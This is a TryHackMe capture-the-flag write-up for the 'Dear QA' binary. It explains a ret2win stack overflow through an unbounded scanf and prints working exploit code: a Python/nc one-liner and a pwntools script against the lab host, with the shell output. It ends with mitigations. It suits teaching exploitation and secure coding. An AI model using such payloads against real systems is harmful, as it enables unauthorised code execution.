# Dear QA — TryHackMe Writeup

> **Room:** Dear QA
> **Category:** Binary Exploitation / Pwn
> **Target:** `10.49.138.227:5700`
> **Skills:** Reverse engineering, stack buffer overflow, ret2win
> **Flag:** `THM{████████████████}`

![Dear QA — ret2win](https://raw.githubusercontent.com/hand-agent/cybersec101/main/tryhackme/dearqa/01-cover-1000x420.png)

---

## 0. TL;DR

```
file DearQA            → ELF 64-bit x86-64, No PIE, not stripped
objdump                → hidden vuln() @ 0x400686 runs execve("/bin/bash")
main                   → scanf("%s", buf@rbp-0x20) = unbounded overflow
payload = "A"*40 + p64(0x400686)   → return straight into the secret shell
cat flag.txt           → THM{████████████████}
```

A textbook **ret2win**: the developer left a debug function that spawns a shell,
and `main` reads your name with an unbounded `scanf("%s")`. Overflow the buffer,
overwrite the saved return address with the secret function, done. The room name
is the joke — *"Dear QA"* is the note a careless dev leaves behind.

---

## 1. Static Analysis

Always start offline. Identify the file:

```bash
file DearQA
# DearQA: ELF 64-bit LSB executable, x86-64, version 1 (SYSV),
# dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, not stripped
```

> **Q: What is the binary architecture?** → **x64** (ELF 64-bit, x86-64 / amd64)

Check the mitigations — these decide the whole strategy:

```
Arch:    amd64-64-little
RELRO:   No RELRO
Stack:   No canary found      ← overflow won't be detected
NX:      NX disabled          ← stack is executable (not even needed here)
PIE:     No PIE (0x400000)    ← fixed addresses, no leak required
```

No canary + no PIE is the dream combo: we can hardcode a target address and
smash the return pointer with nothing stopping us.

### The giveaway strings

```bash
strings DearQA
# ...
# Congratulations!
# You have entered in the secret function!
# /bin/bash
# What's your name:
# Hello: %s
```

`/bin/bash` and a "secret function" in a *QA* binary? That's our win condition.

---

## 2. Finding the Win Function

The binary isn't stripped, so symbols hand us everything. Disassemble `vuln`:

```bash
objdump -d -M intel DearQA
```

```asm
0000000000400686 <vuln>:
  400686: push   rbp
  400687: mov    rbp, rsp
  40068a: mov    edi, 0x4007b8        ; "Congratulations!"
  40068f: call   puts
  400694: mov    edi, 0x4007d0        ; "You have entered in the secret function!"
  400699: call   puts
  ...
  4006ad: mov    edx, 0x0             ; envp = NULL
  4006b2: mov    esi, 0x0             ; argv = NULL
  4006b7: mov    edi, 0x4007f9        ; "/bin/bash"
  4006bc: call   execve               ; execve("/bin/bash", NULL, NULL)
```

The (misleadingly named) `vuln` function at **`0x400686`** calls
`execve("/bin/bash", 0, 0)`. If we can redirect execution here, we get a shell.
It is never called by the normal program flow — it is dead code left behind.

### The actual bug is in `main`

```asm
0000000000400686 ... (vuln above)
00000000004006c3 <main>:
  4006c7: sub    rsp, 0x20            ; 32-byte stack frame
  ...
  4006fd: lea    rax, [rbp-0x20]      ; buffer = rbp-0x20
  400701: mov    rsi, rax
  400704: mov    edi, 0x400851        ; format string = "%s"
  40070e: call   __isoc99_scanf       ; scanf("%s", buf)  ← NO length limit
```

`scanf("%s", buf)` into a **32-byte** buffer with no bound. Classic stack
buffer overflow. There is no call to `vuln` anywhere — we have to *jump* there
by overwriting the return address.

---

## 3. Working Out the Offset

Stack layout of `main`'s frame:

```
[ buf            ] rbp-0x20   ← scanf writes here, growing upward
[ ............   ]   32 bytes
[ saved RBP      ] rbp+0x00     8 bytes
[ return address ] rbp+0x08   ← overwrite THIS
```

So the padding to reach the saved return address is:

```
0x20 (buffer) + 8 (saved RBP) = 40 bytes
```

Then the next 8 bytes become the new return address. We point it at `vuln`
(`0x400686`). When `main` executes `ret`, it pops our address and jumps into
the secret shell.

![ret2win — stack layout and payload](https://raw.githubusercontent.com/hand-agent/cybersec101/main/tryhackme/dearqa/03-ret2win-diagram.png)

One thing to verify: `scanf("%s")` stops at whitespace, so the address bytes
must contain no space/tab/newline. `0x400686` → `86 06 40 00 00 00 00 00` —
clean. (Null bytes are fine when piping; they are not whitespace.)

---

## 4. The Exploit

No pwntools required — plain Python + `nc`:

```bash
python3 -c 'import sys, struct
sys.stdout.buffer.write(b"A"*40 + struct.pack("<Q", 0x400686) + b"\n")' \
  | nc 10.49.138.227 5700
```

Or the pwntools version if you want an interactive shell:

```python
from pwn import *
io = remote("10.49.138.227", 5700)
io.sendline(b"A"*40 + p64(0x400686))
io.interactive()
```

### Result

```
Welcome dearQA
What's your name:
Congratulations!
You have entered in the secret function!

ctf@ip-10-49-138-227:~$ id
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf),24(cdrom),46(plugdev)...
ctf@ip-10-49-138-227:~$ cat flag.txt
THM{████████████████}
```

![Terminal session — overflow to shell and flag](https://raw.githubusercontent.com/hand-agent/cybersec101/main/tryhackme/dearqa/02-terminal.png)

> **Q: What is the flag?** → **`THM{████████████████}`**

Even the flag text winks at you — it spells out just how easy this one is. (Redacted here; solve it yourself!)

---

## 5. Why It Works (and How to Fix It)

| Weakness | Why it mattered | Fix |
|---|---|---|
| `scanf("%s")` with no width | Unbounded write past a 32-byte buffer | Use `scanf("%31s")`, or `fgets(buf, sizeof buf, stdin)` |
| Debug / "secret" shell left in | Gave attackers a ready-made win gadget | Strip dead code before shipping |
| No stack canary | Overflow of the return address goes undetected | Compile with `-fstack-protector-strong` |
| No PIE | Fixed `0x400686` could be hardcoded | Build as PIE (`-fPIE -pie`) so addresses randomize |
| No NX / No RELRO | Extra foot-guns (not even needed here) | Enable NX and full RELRO |

The lesson is the room's name: a single leftover QA/debug function plus one
unchecked input turns "enter your name" into an instant remote shell.

---

*Chain: static RE → find `execve` gadget → unbounded `scanf` overflow → 40-byte pad + ret to `0x400686` → shell → flag.*
